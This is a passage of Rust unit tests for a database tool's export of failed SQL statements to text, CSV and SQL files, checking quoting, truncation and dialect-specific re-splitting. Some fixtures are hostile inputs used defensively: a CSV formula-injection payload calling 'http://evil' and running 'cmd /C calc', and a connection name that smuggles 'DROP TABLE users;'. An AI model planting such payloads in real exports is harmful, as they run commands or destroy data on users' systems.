        assert!(text.contains("captured 26 of 1700000 bytes; the database received the complete statement"), "{text}");
        assert!(!text.contains("at the per-statement limit"));
    }

    #[test]
    fn txt_export_handles_legacy_truncated_records_without_a_byte_count() {
        let dir = tempfile::tempdir().unwrap();
        let legacy = serde_json::json!({
            "type": "failure",
            "fileIndex": 0,
            "fileStatementIndex": 1,
            "statementIndex": 1,
            "sql": "INSERT INTO t VALUES ('x')",
            "sqlTruncated": true,
            "error": "boom",
            "recordedAtMs": 1_760_000_000_100_i64
        })
        .to_string();
        let log = write_log(dir.path(), &format!("{}\n{}\n", meta_line(), legacy));

        let text = derive_text(&log, SqlFileFailureLogFormat::Txt);

        assert!(text.contains("truncated for this failure log only; the database received the complete statement"));
    }

    #[test]
    fn csv_export_writes_bom_crlf_and_rfc4180_quoting() {
        let dir = tempfile::tempdir().unwrap();
        let sql = "INSERT INTO t (a, b) VALUES ('x, y', \"quoted\");\nSELECT '中文';";
        let log = write_log(
            dir.path(),
            &format!("{}\n{}\n{}\n", meta_line(), failure_line(7, sql, "duplicate key"), summary_line(0, 0, false)),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Csv);

        assert!(text.starts_with("\u{feff}file,statement_index,error,statement,truncated\r\n"));
        assert!(text.ends_with("\r\n"), "every CSV record must end with CRLF");
        // Comma, quote and newline force quoting; the embedded quote is doubled
        // and the SQL text itself stays byte-for-byte what the user wrote.
        assert!(text.contains("\"INSERT INTO t (a, b) VALUES ('x, y', \"\"quoted\"\");\nSELECT '中文';\""));
        // The meta and summary records are not spreadsheet rows.
        assert!(!text.contains("executionId"));
    }

    #[test]
    fn csv_export_neutralizes_formula_text_from_the_dump() {
        let dir = tempfile::tempdir().unwrap();
        // Both free-text columns come from untrusted dump content; spreadsheet
        // tooling must never re-evaluate them as formulas on open.
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n",
                meta_line(),
                failure_line(3, "=WEBSERVICE(\"http://evil\")", "=SUM(1)+cmd|' /C calc'!A0"),
                summary_line(0, 1, true)
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Csv);

        assert!(text.contains("'=WEBSERVICE"), "statement column must carry the formula guard");
        assert!(text.contains("'=SUM(1)+cmd"), "error column must carry the formula guard");
    }

    #[test]
    fn selection_filters_records_and_keeps_their_order() {
        let dir = tempfile::tempdir().unwrap();
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n",
                meta_line(),
                failure_line(1, "SELECT 1;", "e1"),
                failure_line(2, "SELECT 2;", "e2"),
                failure_line(3, "SELECT 3;", "e3")
            ),
        );
        let selection: HashSet<SqlFileFailureLogKey> = [
            SqlFileFailureLogKey { file_index: 0, statement_index: 3 },
            SqlFileFailureLogKey { file_index: 0, statement_index: 1 },
        ]
        .into_iter()
        .collect();

        let text = sql_file_failure_log_text(&log, SqlFileFailureLogFormat::Txt, Some(&selection), u64::MAX).unwrap();

        assert!(text.contains("SELECT 1;") && text.contains("SELECT 3;"));
        assert!(!text.contains("SELECT 2;"));
        assert!(text.find("SELECT 1;").unwrap() < text.find("SELECT 3;").unwrap());
    }

    #[test]
    fn a_partially_written_trailing_record_is_ignored() {
        let dir = tempfile::tempdir().unwrap();
        let log = write_log(
            dir.path(),
            &format!("{}\n{}\n{}", meta_line(), failure_line(1, "SELECT 1;", "e1"), "{\"type\":\"fail"),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Txt);

        assert!(text.contains("SELECT 1;"));
        // The half-written record must not leak into the export in any form.
        assert!(!text.contains("{\"type\":\"fail"));
    }

    #[test]
    fn a_corrupt_complete_line_is_reported_instead_of_silently_dropped() {
        let dir = tempfile::tempdir().unwrap();
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\nnot json\n{}\n",
                meta_line(),
                failure_line(1, "SELECT 1;", "e1"),
                summary_line(0, 0, false)
            ),
        );

        let error = sql_file_failure_log_text(&log, SqlFileFailureLogFormat::Txt, None, u64::MAX).unwrap_err();
        assert_eq!(error, SqlFileFailureLogDeriveError::Corrupt { line: 3 });
    }

    #[test]
    fn a_missing_run_summary_is_stated_instead_of_invented() {
        let dir = tempfile::tempdir().unwrap();
        // Cancelled execution: the log stops after the failures.
        let log = write_log(dir.path(), &format!("{}\n{}\n", meta_line(), failure_line(1, "SELECT 1;", "e1")));

        let text = derive_text(&log, SqlFileFailureLogFormat::Txt);

        assert!(text.contains("Run summary: not recorded"));
        assert!(!text.contains("Run summary: 0 succeeded"));
        assert!(!text.contains("finished:"));
    }

    #[test]
    fn txt_export_keeps_a_summary_without_a_finish_time() {
        let dir = tempfile::tempdir().unwrap();
        let mut summary: serde_json::Value = serde_json::from_str(&summary_line(0, 0, false)).unwrap();
        summary.as_object_mut().unwrap().remove("finishedAtMs");
        let log = write_log(dir.path(), &format!("{}\n{summary}\n", meta_line()));

        let text = derive_text(&log, SqlFileFailureLogFormat::Txt);

        assert!(text.contains("Run summary: 6 succeeded, 2 failed, 4 rows affected, 1200 ms"));
        assert!(!text.contains("finished:"));
    }

    #[test]
    fn truncation_and_omissions_are_reported() {
        let dir = tempfile::tempdir().unwrap();
        let log = write_log(
            dir.path(),
            &format!("{}\n{}\n{}\n", meta_line(), failure_line(1, "SELECT 1;", "e1"), summary_line(9, 2, true)),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Txt);

        assert!(text.contains(
            "truncation: 2 statement(s) logged with truncated text, 9 failure(s) not logged, log truncated: yes"
        ));
    }

    #[test]
    fn clipboard_text_is_refused_over_the_byte_cap() {
        let dir = tempfile::tempdir().unwrap();
        let log =
            write_log(dir.path(), &format!("{}\n{}\n", meta_line(), failure_line(1, &"SELECT 1;".repeat(200), "e1")));

        let error = sql_file_failure_log_text(&log, SqlFileFailureLogFormat::Txt, None, 256).unwrap_err();
        assert_eq!(error, SqlFileFailureLogDeriveError::TooLarge { limit: 256 });
    }

    #[test]
    fn file_export_streams_to_the_destination_and_reports_counts() {
        let dir = tempfile::tempdir().unwrap();
        let log = write_log(
            dir.path(),
            &format!("{}\n{}\n{}\n", meta_line(), failure_line(1, "SELECT 1;", "e1"), summary_line(0, 0, false)),
        );
        let destination = dir.path().join("export.csv");

        let summary = export_sql_file_failure_log(&log, &destination, SqlFileFailureLogFormat::Csv, None).unwrap();

        assert_eq!(summary.records, 1);
        assert!(summary.run_summary_present);
        assert_eq!(summary.bytes, std::fs::metadata(&destination).unwrap().len());
        assert!(std::fs::read_to_string(&destination).unwrap().contains("SELECT 1;"));
    }

    #[test]
    fn sql_format_parses_and_maps_extension() {
        assert_eq!(SqlFileFailureLogFormat::parse("sql"), Some(SqlFileFailureLogFormat::Sql));
        assert_eq!(SqlFileFailureLogFormat::parse("  SQL "), Some(SqlFileFailureLogFormat::Sql));
        assert_eq!(SqlFileFailureLogFormat::Sql.extension(), "sql");
    }

    #[test]
    fn sql_export_renders_commented_reasons_semicolons_and_re_splits_cleanly() {
        let dir = tempfile::tempdir().unwrap();
        let multi_file_failure = serde_json::json!({
            "type": "failure",
            "fileIndex": 1,
            "fileName": "02_orders.sql",
            "fileStatementIndex": 3,
            "statementIndex": 8,
            "sql": "UPDATE orders\nSET total = -1\nWHERE id = 42;",
            "sqlTruncated": false,
            "error": "ERROR: check constraint \"orders_total_positive\" violated\nDETAIL: Failing row contains (42, -1).\r\nHINT: total must be >= 0\rCONTEXT: SQL statement",
            "recordedAtMs": 1_760_000_000_200_i64
        })
        .to_string();
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n",
                meta_line(),
                failure_line(644, "INSERT INTO users (id, name) VALUES (1, 'Alice')", "ORA-12899: value too large"),
                multi_file_failure,
                summary_line(0, 0, false)
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Sql);

        assert!(text.starts_with("-- DBX SQL file execution failed statements\n"));
        assert!(text.contains("-- Connection: MySQL (conn-1)\n"));
        assert!(text.contains("-- Database: shop\n"));
        assert!(text.contains("-- Statement #644 (a.sql)\n-- Error: ORA-12899: value too large\nINSERT INTO users (id, name) VALUES (1, 'Alice');\n"));
        assert!(text.contains("-- Statement #8 (02_orders.sql, statement #3 in file)\n"));
        assert!(text.contains("-- Error: ERROR: check constraint \"orders_total_positive\" violated\n"));
        assert!(text.contains("-- DETAIL: Failing row contains (42, -1).\n"));
        assert!(text.contains("-- HINT: total must be >= 0\n"));
        assert!(text.contains("-- CONTEXT: SQL statement\n"));
        assert!(!text.contains("WHERE id = 42;;"), "must not duplicate an existing semicolon");
        assert!(text.contains("-- Run summary: 6 succeeded, 2 failed, 4 rows affected, 1200 ms\n"));

        // Round-trip through the real SQL statement splitter to prove the
        // exported `.sql` file splits back into the exact failed statements.
        let mut splitter = crate::sql::SqlStatementSplitter::with_options(crate::sql::SqlParsingOptions::default());
        let mut statements = splitter.push_chunk(&text);
        statements.extend(splitter.finish());
        assert_eq!(statements.len(), 2, "exported SQL should split into 2 executable statements:\n{text}");
        assert!(statements[0].contains("INSERT INTO users (id, name) VALUES (1, 'Alice')"));
        assert!(statements[1].contains("UPDATE orders\nSET total = -1\nWHERE id = 42"));
    }

    #[test]
    fn sql_export_handles_trailing_comments_quotes_and_dollar_quotes() {
        let dir = tempfile::tempdir().unwrap();
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n{}\n{}\n",
                meta_line(),
                failure_line(1, "INSERT INTO t VALUES (1) -- trailing comment", "err1"),
                failure_line(2, "SELECT 'text -- not a comment'", "err2"),
                failure_line(3, "INSERT INTO t VALUES (3); -- already terminated", "err3"),
                failure_line(4, "INSERT INTO t VALUES (4); /* block */", "err4"),
                failure_line(5, "CREATE FUNCTION f() RETURNS int AS $$ SELECT 1; -- inside $$ LANGUAGE sql", "err5"),
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Sql);

        assert!(text.contains("INSERT INTO t VALUES (1) -- trailing comment\n;\n"), "{text}");
        assert!(text.contains("SELECT 'text -- not a comment';\n"), "{text}");
        assert!(text.contains("INSERT INTO t VALUES (3); -- already terminated\n"), "{text}");
        assert!(!text.contains("-- already terminated\n;"), "{text}");
        assert!(text.contains("INSERT INTO t VALUES (4); /* block */\n"), "{text}");
        assert!(!text.contains("/* block */;"), "{text}");
        assert!(
            text.contains("CREATE FUNCTION f() RETURNS int AS $$ SELECT 1; -- inside $$ LANGUAGE sql;\n"),
            "{text}"
        );
        assert!(text.contains("-- Run summary: not recorded"));
    }

    #[test]
    fn sql_export_comments_out_truncated_statements_so_later_sql_stays_valid() {
        let dir = tempfile::tempdir().unwrap();
        // Cut right inside a single-quoted string: leaving it uncommented would
        // swallow every later statement in the exported `.sql` file.
        let truncated = serde_json::json!({
            "type": "failure",
            "fileIndex": 0,
            "fileName": "dump.sql",
            "fileStatementIndex": 10,
            "statementIndex": 10,
            "sql": "INSERT INTO blobs VALUES ('unclosed literal\nsecond line",
            "sqlBytes": 5_000_000,
            "sqlTruncated": true,
            "error": "Packet too large",
            "recordedAtMs": 1_760_000_000_100_i64
        })
        .to_string();
        let legacy_truncated = serde_json::json!({
            "type": "failure",
            "fileIndex": 0,
            "fileName": "dump.sql",
            "fileStatementIndex": 11,
            "statementIndex": 11,
            "sql": "INSERT INTO blobs VALUES ('legacy",
            "sqlTruncated": true,
            "error": "Packet too large",
            "recordedAtMs": 1_760_000_000_150_i64
        })
        .to_string();
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n{}\n",
                meta_line(),
                truncated,
                legacy_truncated,
                failure_line(12, "INSERT INTO ok_next VALUES (99)", "duplicate key"),
                summary_line(0, 2, false)
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Sql);

        assert!(
            text.contains("-- NOTE: Statement text was truncated in the failure log (captured 55 of 5000000 bytes;")
        );
        assert!(text.contains("-- NOTE: Statement text was truncated in the failure log only;"));
        assert!(text.contains("-- INSERT INTO blobs VALUES ('unclosed literal\n-- second line\n"));
        assert!(text.contains("-- INSERT INTO blobs VALUES ('legacy\n"));
        assert!(text.contains("INSERT INTO ok_next VALUES (99);\n"));

        let mut splitter = crate::sql::SqlStatementSplitter::with_options(crate::sql::SqlParsingOptions::default());
        let mut statements = splitter.push_chunk(&text);
        statements.extend(splitter.finish());
        assert_eq!(statements.len(), 1, "only the complete statement should remain executable:\n{text}");
        assert!(statements[0].contains("INSERT INTO ok_next VALUES (99)"));
    }

    #[test]
    fn sql_export_filters_selection_and_sanitizes_metadata_newlines() {
        let dir = tempfile::tempdir().unwrap();
        let meta = serde_json::json!({
            "type": "meta",
            "executionId": "exec-1",
            "connectionId": "conn-1",
            "connectionName": "Prod\nDROP TABLE users;",
            "database": "shop",
            "schema": "public",
            "startedAtMs": 1_760_000_000_000_i64,
            "files": [{ "index": 0, "name": "a.sql", "path": "/tmp/a.sql" }],
            "maxStatementBytes": 262_144,
            "maxTotalBytes": 209_715_200_u64
        })
        .to_string();
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n",
                meta,
                failure_line(1, "INSERT INTO t VALUES (1)", "e1"),
                failure_line(2, "INSERT INTO t VALUES (2)", "e2"),
                failure_line(3, "INSERT INTO t VALUES (3)", "e3")
            ),
        );
        let selection: HashSet<SqlFileFailureLogKey> = [
            SqlFileFailureLogKey { file_index: 0, statement_index: 3 },
            SqlFileFailureLogKey { file_index: 0, statement_index: 1 },
        ]
        .into_iter()
        .collect();
        let destination = dir.path().join("selected-failures.sql");

        let summary =
            export_sql_file_failure_log(&log, &destination, SqlFileFailureLogFormat::Sql, Some(&selection)).unwrap();
        let text = std::fs::read_to_string(&destination).unwrap();

        assert_eq!(summary.records, 2);
        assert!(text.contains("-- Connection: Prod\n-- DROP TABLE users; (conn-1)\n"));
        assert!(text.contains("-- Database: shop / Schema: public\n"));
        assert!(text.contains("INSERT INTO t VALUES (1);"));
        assert!(!text.contains("INSERT INTO t VALUES (2);"));
        assert!(text.contains("INSERT INTO t VALUES (3);"));

        let mut splitter = crate::sql::SqlStatementSplitter::with_options(crate::sql::SqlParsingOptions::default());
        let mut statements = splitter.push_chunk(&text);
        statements.extend(splitter.finish());
        assert_eq!(statements.len(), 2, "injected metadata newline must remain commented:\n{text}");
    }

    fn meta_line_for_dialect(db_type: &str, compatibility_mode: Option<&str>) -> String {
        let mut value = serde_json::json!({
            "type": "meta",
            "executionId": "exec-dialect",
            "connectionId": "conn-dialect",
            "connectionName": "DialectConn",
            "databaseType": db_type,
            "database": "app",
            "startedAtMs": 1_760_000_000_000_i64,
            "files": [{ "index": 0, "name": "migration.sql", "path": "/tmp/migration.sql", "sizeBytes": 128 }],
            "maxStatementBytes": 262_144,
            "maxTotalBytes": 209_715_200_u64
        });
        if let Some(mode) = compatibility_mode {
            value.as_object_mut().unwrap().insert("sqlCompatibilityMode".to_string(), serde_json::json!(mode));
        }
        value.to_string()
    }

    fn re_split_with_import_splitter(
        sql: &str,
        db_type: Option<DatabaseType>,
        compatibility_mode: Option<&str>,
    ) -> Vec<String> {
        let options = db_type
            .map(|db_type| SqlParsingOptions::for_database_type_and_compatibility(db_type, compatibility_mode))
            .unwrap_or_default();
        let mut splitter = StreamingSqlFileSplitter::new(db_type, options, false);
        let mut statements = splitter.push_chunk(sql);
        assert_eq!(splitter.incomplete_tail_reason(), None, "exported SQL left incomplete tail:\n{sql}");
        statements.extend(splitter.finish());
        statements.into_iter().map(|statement| statement.sql).collect()
    }

    #[test]
    fn sql_export_sqlserver_preserves_two_go_create_view_batches_for_ssms_and_reimport() {
        let dir = tempfile::tempdir().unwrap();
        let view_one = "CREATE VIEW dbo.v_first AS\nSELECT id FROM dbo.missing_first;";
        let view_two = "CREATE VIEW dbo.v_second AS\nSELECT id FROM dbo.missing_second";
        let trailing_comment_batch = "DECLARE @x INT = 1;\nINSERT INTO dbo.missing_items VALUES (@x) -- trailing note";
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n{}\n",
                meta_line_for_dialect("sqlserver", None),
                failure_line(1, view_one, "Invalid object name 'dbo.missing_first'."),
                failure_line(2, view_two, "Invalid object name 'dbo.missing_second'."),
                failure_line(3, trailing_comment_batch, "Invalid object name 'dbo.missing_items'."),
                summary_line(0, 0, false),
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Sql);

        assert!(text.contains("-- Dialect: sqlserver\n"), "{text}");
        assert!(text.contains(&format!("{view_one}\nGO\n")), "{text}");
        assert!(text.contains(&format!("{view_two}\nGO\n")), "{text}");
        assert!(text.contains(&format!("{trailing_comment_batch}\nGO\n")), "{text}");
        assert!(
            !text.contains("dbo.missing_second;\n"),
            "SQL Server batch should delimit with GO, not inject ;\n{text}"
        );

        // Streaming SQL file importer must split the exported file back into the
        // exact 3 separate batches with no comment-only trailing footer batch.
        let streaming_batches = re_split_with_import_splitter(&text, Some(DatabaseType::SqlServer), None);
        assert_eq!(streaming_batches.len(), 3, "expected 3 SQL Server GO batches:\n{text}");
        assert!(streaming_batches[0].ends_with(view_one));
        assert!(streaming_batches[1].ends_with(view_two));
        assert!(streaming_batches[2].ends_with(trailing_comment_batch));

        // Non-streaming SSMS-equivalent `split_sql_batches` must yield the exact
        // same 3 batches in original order (preserving leading DDL comments).
        let batches = crate::sql::split_sql_batches(&text);
        assert_eq!(batches.len(), 3, "expected 3 split_sql_batches results:\n{text}");
        assert!(batches[0].ends_with(view_one) && !batches[0].contains("v_second"));
        assert!(batches[1].ends_with(view_two) && !batches[1].contains("v_first"));
        assert!(batches[2].ends_with(trailing_comment_batch) && !batches[2].contains("v_second"));
    }

    #[test]
    fn sql_export_sqlserver_handles_brackets_strings_with_go_nested_comments_and_unterminated_tails() {
        let dir = tempfile::tempdir().unwrap();
        let bracket_batch = "SELECT [col--name] FROM dbo.missing_t";
        let go_in_string = "SELECT 'line1\nGO\nline2' FROM dbo.missing_t";
        let trailing_backslash = "SELECT 'C:\\' FROM dbo.missing_t";
        let nested_comment = "SELECT /* outer /* inner */ still */ 1 FROM dbo.missing_t";
        let already_has_go = "SELECT 5 FROM dbo.missing_t\nGO";
        let unclosed_nested = "SELECT /* outer /* inner */ unclosed FROM dbo.missing_t";
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n",
                meta_line_for_dialect("sqlserver", None),
                failure_line(1, bracket_batch, "e1"),
                failure_line(2, go_in_string, "e2"),
                failure_line(3, trailing_backslash, "e3"),
                failure_line(4, nested_comment, "e4"),
                failure_line(5, already_has_go, "e5"),
                failure_line(6, unclosed_nested, "e6"),
                failure_line(7, "SELECT 7 FROM dbo.missing_t", "e7"),
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Sql);

        assert!(text.contains(&format!("{bracket_batch}\nGO\n")), "{text}");
        assert!(text.contains(&format!("{go_in_string}\nGO\n")), "{text}");
        assert!(text.contains(&format!("{trailing_backslash}\nGO\n")), "{text}");
        assert!(text.contains(&format!("{nested_comment}\nGO\n")), "{text}");
        assert!(!text.contains("SELECT 5 FROM dbo.missing_t\nGO\nGO"), "must not duplicate GO:\n{text}");
        assert!(text.contains("-- NOTE: Statement ends inside an unclosed block comment;"), "{text}");
        assert!(text.contains(&format!("-- {unclosed_nested}\n")), "{text}");

        let streaming_batches = re_split_with_import_splitter(&text, Some(DatabaseType::SqlServer), None);
        assert_eq!(streaming_batches.len(), 6, "unclosed batch must be commented out without eating batch #7:\n{text}");
        assert!(streaming_batches[0].ends_with(bracket_batch));
        assert!(streaming_batches[1].ends_with(go_in_string));
        assert!(streaming_batches[2].ends_with(trailing_backslash));
        assert!(streaming_batches[3].ends_with(nested_comment));
        assert!(streaming_batches[4].ends_with("SELECT 5 FROM dbo.missing_t"));
        assert!(streaming_batches[5].ends_with("SELECT 7 FROM dbo.missing_t"));
    }

    #[test]
    fn sql_export_mysql_respects_hash_comments_dash_spacing_escapes_and_routine_delimiters() {
        let dir = tempfile::tempdir().unwrap();
        let proc_sql = "CREATE PROCEDURE p_bad()\nBEGIN\n  INSERT INTO missing_t VALUES (1);\n  INSERT INTO missing_t VALUES (2);\nEND";
        let proc_with_double_semi =
            "CREATE PROCEDURE p_semi()\nBEGIN\n  SELECT ';;';\n  INSERT INTO missing_t VALUES (3);\nEND";
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n{}\n{}\n{}\n",
                meta_line_for_dialect("mysql", None),
                failure_line(1, "INSERT INTO t VALUES (1) # trailing hash comment", "e1"),
                failure_line(2, "INSERT INTO t VALUES (2); # already terminated", "e2"),
                failure_line(3, "SELECT 1--2", "e3"),
                failure_line(4, "INSERT INTO t VALUES ('it\\'s')", "e4"),
                failure_line(5, proc_sql, "e5"),
                failure_line(6, proc_with_double_semi, "e6"),
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Sql);

        assert!(text.contains("-- Dialect: mysql\n"), "{text}");
        assert!(text.contains("INSERT INTO t VALUES (1) # trailing hash comment\n;\n"), "{text}");
        assert!(text.contains("INSERT INTO t VALUES (2); # already terminated\n"), "{text}");
        assert!(!text.contains("# already terminated\n;"), "{text}");
        assert!(text.contains("SELECT 1--2;\n"), "MySQL --2 is subtraction, not a comment:\n{text}");
        assert!(text.contains("INSERT INTO t VALUES ('it\\'s');\n"), "{text}");
        assert!(text.contains(&format!("DELIMITER ;;\n{proc_sql}\n;;\nDELIMITER ;\n")), "{text}");
        assert!(text.contains(&format!("DELIMITER ;;;\n{proc_with_double_semi}\n;;;\nDELIMITER ;\n")), "{text}");

        let re_split = re_split_with_import_splitter(&text, Some(DatabaseType::Mysql), None);
        assert_eq!(re_split.len(), 6, "exported MySQL SQL should re-split into 6 statements:\n{text}");
        assert!(re_split[0].contains("INSERT INTO t VALUES (1)"));
        assert!(re_split[1].contains("INSERT INTO t VALUES (2)"));
        assert!(re_split[2].contains("SELECT 1--2"));
        assert!(re_split[3].contains("INSERT INTO t VALUES ('it\\'s')"));
        assert_eq!(re_split[4], proc_sql);
        assert_eq!(re_split[5], proc_with_double_semi);
    }

    #[test]
    fn sql_export_postgres_respects_standard_conforming_strings_escape_strings_and_nested_comments() {
        let dir = tempfile::tempdir().unwrap();
        let dollar_fn = "CREATE FUNCTION f() RETURNS int AS $$ BEGIN RETURN 1; END; $$ LANGUAGE plpgsql";
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n",
                meta_line_for_dialect("postgres", None),
                failure_line(1, "INSERT INTO t VALUES ('C:\\')", "e1"),
                failure_line(2, "INSERT INTO t VALUES ('C:\\');", "e2"),
                failure_line(3, "INSERT INTO t VALUES (E'it\\'s')", "e3"),
                failure_line(4, dollar_fn, "e4"),
                failure_line(5, "SELECT /* outer /* inner */ still */ 1", "e5"),
                failure_line(6, "SELECT /* outer /* inner */ unclosed", "e6"),
                failure_line(7, "SELECT 1--2", "e7"),
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Sql);

        assert!(text.contains("-- Dialect: postgres\n"), "{text}");
        assert!(text.contains("INSERT INTO t VALUES ('C:\\');\n"), "{text}");
        assert!(!text.contains("INSERT INTO t VALUES ('C:\\');;"), "must not misread \\' as escaped in PG:\n{text}");
        assert!(text.contains("INSERT INTO t VALUES (E'it\\'s');\n"), "{text}");
        assert!(text.contains(&format!("{dollar_fn};\n")), "{text}");
        assert!(!text.contains(&format!("{dollar_fn}\n/\n")), "PG dollar-quoted function uses ; not /:\n{text}");
        assert!(text.contains("SELECT /* outer /* inner */ still */ 1;\n"), "{text}");
        assert!(text.contains("-- NOTE: Statement ends inside an unclosed block comment;"), "{text}");
        assert!(text.contains("SELECT 1--2\n;\n"), "PostgreSQL treats --2 as a line comment:\n{text}");

        let re_split = re_split_with_import_splitter(&text, Some(DatabaseType::Postgres), None);
        assert_eq!(re_split.len(), 6, "unclosed nested comment should be skipped cleanly:\n{text}");
        assert!(re_split[0].contains("INSERT INTO t VALUES ('C:\\')"));
        assert!(re_split[1].contains("INSERT INTO t VALUES ('C:\\')"));
        assert!(re_split[2].contains("INSERT INTO t VALUES (E'it\\'s')"));
        assert!(re_split[3].contains(dollar_fn));
        assert!(re_split[4].contains("SELECT /* outer /* inner */ still */ 1"));
        assert!(re_split[5].contains("SELECT 1--2"));
    }

    #[test]
    fn sql_export_oracle_uses_slash_for_plsql_and_semicolon_for_regular_sql() {
        let dir = tempfile::tempdir().unwrap();
        let q_quote_sql = "INSERT INTO t VALUES (q'[don't; split]')";
        let plsql_proc = "CREATE OR REPLACE PROCEDURE p1 AS\nBEGIN\n  INSERT INTO missing_t VALUES (1);\nEND;";
        let broken_plsql = "CREATE OR REPLACE PROCEDURE p2 AS\nBEGIN\n  INSERT INTO missing_t VALUES (2);";
        let trailing_sql = "INSERT INTO t VALUES (4)";
        let log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n{}\n{}\n",
                meta_line_for_dialect("oracle", None),
                failure_line(1, q_quote_sql, "e1"),
                failure_line(2, plsql_proc, "e2"),
                failure_line(3, broken_plsql, "e3"),
                failure_line(4, trailing_sql, "e4"),
            ),
        );

        let text = derive_text(&log, SqlFileFailureLogFormat::Sql);

        assert!(text.contains("-- Dialect: oracle\n"), "{text}");
        assert!(text.contains(&format!("{q_quote_sql};\n")), "{text}");
        assert!(!text.contains(&format!("{q_quote_sql};\n/\n")), "regular Oracle SQL must not emit /:\n{text}");
        assert!(text.contains(&format!("{plsql_proc}\n/\n")), "{text}");
        assert!(text.contains(&format!("{broken_plsql}\n/\n")), "{text}");
        assert!(text.contains(&format!("{trailing_sql};\n")), "{text}");

        let re_split = re_split_with_import_splitter(&text, Some(DatabaseType::Oracle), None);
        assert_eq!(re_split.len(), 4, "exported Oracle SQL must keep broken PL/SQL isolated:\n{text}");
        assert!(re_split[0].contains(q_quote_sql));
        assert!(re_split[1].contains(plsql_proc));
        assert!(re_split[2].contains(broken_plsql));
        assert!(re_split[3].contains(trailing_sql));
    }

    #[test]
    fn sql_export_clickhouse_gaussdb_kingbase_compat_and_unknown_database_type() {
        let dir = tempfile::tempdir().unwrap();

        // ClickHouse `//` and `# ` line comments
        let ch_log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n",
                meta_line_for_dialect("clickhouse", None),
                failure_line(1, "SELECT 1 // ch comment", "e1"),
                failure_line(2, "SELECT 2 # ch hash comment", "e2"),
            ),
        );
        let ch_text = derive_text(&ch_log, SqlFileFailureLogFormat::Sql);
        assert!(ch_text.contains("SELECT 1 // ch comment\n;\n"), "{ch_text}");
        assert!(ch_text.contains("SELECT 2 # ch hash comment\n;\n"), "{ch_text}");
        assert_eq!(re_split_with_import_splitter(&ch_text, Some(DatabaseType::ClickHouse), None).len(), 2);

        // GaussDB distinguishes PG dollar-quoted routines (`;`) from Oracle-style PL/SQL (`/`)
        let gauss_dollar = "CREATE FUNCTION f_pg() RETURNS int AS $$ BEGIN RETURN 1; END; $$ LANGUAGE plpgsql";
        let gauss_plsql = "CREATE OR REPLACE PROCEDURE p_ora AS\nBEGIN\n  NULL;\nEND;";
        let gauss_log = write_log(
            dir.path(),
            &format!(
                "{}\n{}\n{}\n",
                meta_line_for_dialect("gaussdb", None),
                failure_line(1, gauss_dollar, "e1"),
                failure_line(2, gauss_plsql, "e2"),
            ),
        );
        let gauss_text = derive_text(&gauss_log, SqlFileFailureLogFormat::Sql);
        assert!(gauss_text.contains(&format!("{gauss_dollar};\n")), "{gauss_text}");
        assert!(gauss_text.contains(&format!("{gauss_plsql}\n/\n")), "{gauss_text}");
        assert_eq!(re_split_with_import_splitter(&gauss_text, Some(DatabaseType::Gaussdb), None).len(), 2);

        // Kingbase with runtime MySQL compatibility mode attached on failure record
        let kb_failure = serde_json::json!({
            "type": "failure",
            "fileIndex": 0,
            "fileName": "a.sql",
            "fileStatementIndex": 1,
            "statementIndex": 1,
            "sql": "INSERT INTO t VALUES (1) # mysql-mode comment",
            "sqlTruncated": false,
            "sqlCompatibilityMode": "mysql",
            "error": "e1",
            "recordedAtMs": 1_760_000_000_100_i64
        })
        .to_string();
        let kb_log = write_log(dir.path(), &format!("{}\n{}\n", meta_line_for_dialect("kingbase", None), kb_failure));
        let kb_text = derive_text(&kb_log, SqlFileFailureLogFormat::Sql);
        assert!(kb_text.contains("INSERT INTO t VALUES (1) # mysql-mode comment\n;\n"), "{kb_text}");
        assert_eq!(re_split_with_import_splitter(&kb_text, Some(DatabaseType::Kingbase), Some("mysql")).len(), 1);

        // Forward compatibility: unknown future databaseType falls back cleanly instead of Corrupt
        let unknown_log = write_log(
            dir.path(),
            &format!("{}\n{}\n", meta_line_for_dialect("future_engine_v9", None), failure_line(1, "SELECT 1", "e1")),
        );
        let unknown_text = derive_text(&unknown_log, SqlFileFailureLogFormat::Sql);
        assert!(unknown_text.contains("SELECT 1;\n"), "{unknown_text}");
    }
}
